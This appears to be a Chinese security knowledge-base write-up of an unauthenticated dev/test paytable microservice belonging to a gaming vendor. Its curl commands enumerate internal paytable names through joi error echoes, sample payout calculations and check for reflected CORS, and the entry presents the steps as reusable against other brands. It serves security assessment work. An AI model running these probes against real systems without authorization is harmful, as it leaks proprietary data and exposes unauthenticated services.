# RGS 主域 paytable 微服务 dev/test 未鉴权（枚举 + 派彩计算）

> 同族参照：kb#1205 是 `paytable.<env>.sweeps.<brand>.com` 品牌实例（159 项、`/testBetResult` 可用）。
> 本条是 **rgs 主域实例**，差异：104 项；`/testBetResult`、`/paytables/*` 均 404；额外做了
> 泛解析对照与 CT/DNS 生产面证否。打其它品牌时先按本条五步走，端点面以实际探测为准。

## 结论

`paytable.<env>.rgs.<vendor>.tech`（Node.js/Express + joi）在 dev / test 环境**没有挂认证中间件**，
匿名即可访问只读计算面：

| 路由 | 方法 | 匿名结果 |
|---|---|---|
| `/paytableNames` | GET | 200，返回启用中的 paytable 列表（本实例 104 项） |
| `/betResult` | GET | 200，返回派彩计算结果（amountWon / credits） |
| `/health` | GET | 200 `"OK"` |
| `/testBetResult`、`/paytables/*` | GET | 404 `Method not found`（本实例无此端点） |

同一份数据在同厂商主 API `api.production.<vendor>.tech/platforms/<brand>/paytables/paytableNames`
上返回 `401 {"message":"invalid access token"}` —— 差分成因是该平行微服务漏挂认证，
而非数据本身公开。

**影响边界**：仅 dev / test 环境，不能直接动钱，故定 low。价值在于：
内部/实验 paytable 命名（reskin、freegame、实验表）与游戏数学（赔付分布）泄露。

## 前置

- 网络可达（dev / test 微服务对公网开放）。
- **无需任何账号、Cookie 或 Authorization 头**。
- 执行机有系统代理时必须 `curl --noproxy '*'`，否则代理边缘回包会污染判定。

## ① 定性：启用中的 paytable 列表

```bash
curl -sk --noproxy '*' -D - \
  'https://paytable.dev.rgs.<vendor>.tech/paytableNames'
```

判据：`HTTP/2 200`、`content-type: application/json; charset=utf-8`、
`content-length` 与条目数吻合、body `{"paytableNames":[...]}`。

本实例实测：`content-length: 1953`，104 项（`ACES_HIGH`、`ALABAMA_7S`、
`ARROW_BALANCED_1` … `WINTER_WONDERLAND`）。

换 test 子域重放，若返回**逐字节相同的数据 + 相同 ETag**，可作两环境同源代码的旁证：

```bash
curl -sk --noproxy '*' -D - 'https://paytable.test.rgs.<vendor>.tech/paytableNames'
# → 200，同一份 104 项，ETag: W/"7a1-A+pge+5vOcE+UftUFZpfR4v6lys"
```

## ② 全量白名单：借 joi 校验错误回显

传任意非法 paytableName，joi 的 `isIn` 约束会把整个合法值集合写进错误信息：

```bash
curl -sk --noproxy '*' -o zzz.json -w 'HTTP %{http_code} %{size_download}B\n' \
  'https://paytable.dev.rgs.<vendor>.tech/betResult?paytableName=ZZZ&betAmount=1&currency=POINTS'
```

响应：`400`、约 3179B：

```json
{"message":[{"property":"paytableName",
  "constraints":{"isIn":"paytableName must be one of the following values: ACES_HIGH, ALABAMA_7S, ..."}}]}
```

提取全量表名（无需有效名即可枚举，含 `ARROW_*` / `CFIX_NGIG_*` / `NGIG_*` /
`RESKIN_*` / `PADDYS_*` 等内部与实验表）：

```bash
curl -s 'https://paytable.dev.rgs.<vendor>.tech/betResult?paytableName=ZZZ' \
 | python3 -c "import sys,json;print('\n'.join(json.load(sys.stdin)['message'][0]['constraints']['isIn'].split('values: ')[1].split(', ')))" \
 > paytables.txt
```

## ③ 派彩计算（游戏数学）

```bash
curl -sk --noproxy '*' \
  'https://paytable.dev.rgs.<vendor>.tech/betResult?paytableName=PIRATES&betAmount=10&currency=POINTS'
```

响应：

```json
{"result":{"amountWon":0,
 "credits":[{"paytableNames":["PIRATES_FREEGAMES"],"creditValue":10,"currency":"POINTS"}]}}
```

- 单次结果随机，`amountWon` 可能为 0；重复请求可命中 freegame 分支
  （返回 `credits:[{paytableNames:["<X>_FREEGAMES"],creditValue:N}]`）。
- 遍历 `paytables.txt` + 扫描 `betAmount` 即可采样赔付分布，还原 paytable 数学。
- test 子域同请求 `200 {"result":{"amountWon":0}}`。

## ④ 对照（必做，用于把「公开数据」排除掉）

```bash
# a) 主 API 同名数据被认证中间件保护
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://api.production.rgs.<vendor>.tech/platforms/<brand>/paytables/paytableNames'
# → 401 {"message":"invalid access token"}；/paytables/rtp 同样 401

# b) 排除泛解析兜底：随机子域应与 paytable 主机表现不同
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://random-xyz20709.dev.rgs.<vendor>.tech/paytableNames'
# → 404 Method not found（而 paytable.dev... → 200）⇒ paytable 由独立服务承载
```

```bash
# c) 生产面证否：CT / DNS 枚举 rgs 域下是否存在 paytable.* 生产主机
#    （crt.sh / subfinder + dnsx；本实例未发现生产 paytable 主机）
```

结论：finding 的「平行微服务漏挂认证」模式**未延伸到生产**，影响面限定 dev / test。

## ⑤ 附带：CORS 反射 + credentials

带任意 Origin 时 paytable 路由回显：

```
access-control-allow-origin: https://evil.example.com
access-control-allow-credentials: true
```

由于路由本身免认证，CORS 缺陷不额外提权，仅说明使用了默认宽松 CORS 中间件。

## 写面 / 注入面（已证否，别重复试）

- `POST/PUT/PATCH/DELETE` 一律 `404 Method not found`。
- 未知 query 参数被 joi whitelist 拒绝，无参数注入 / SSRF 入口。
- 纯只读数学计算服务，攻击面就是「读 + 枚举」。

## 判据速查

1. `/paytableNames` 200 + Express 头 ⇒ 未鉴权成立。
2. `betResult?paytableName=ZZZ` 400 + joi `isIn` ⇒ 拿到全量内部表名。
3. 主 API 同路径 401 ⇒ 定性为认证边界绕过（漏挂中间件）。
4. 随机子域 404 ⇒ 排除泛解析兜底，确认是独立服务。
5. CT/DNS 无生产同类主机 ⇒ 影响面只到 dev / test，严重度定 low。
6. 若目标只有 production 面 / 主 API 401 / 无 paytable 子域 ⇒ 直接放弃。

## 常见失败原因

- 回 `401 invalid access token` ⇒ 打成了主 API 主机名，应换 `paytable.` 子域。
- 回 `404 Method not found` ⇒ 该路径不存在（本 rgs 实例的 `/testBetResult` 就是 404，
  与 sweeps 品牌实例不同，不要照搬脚本）。
- 回 5xx / HTML 页面 ⇒ 走到了平台前端或代理边缘，加 `--noproxy '*'` 重试。
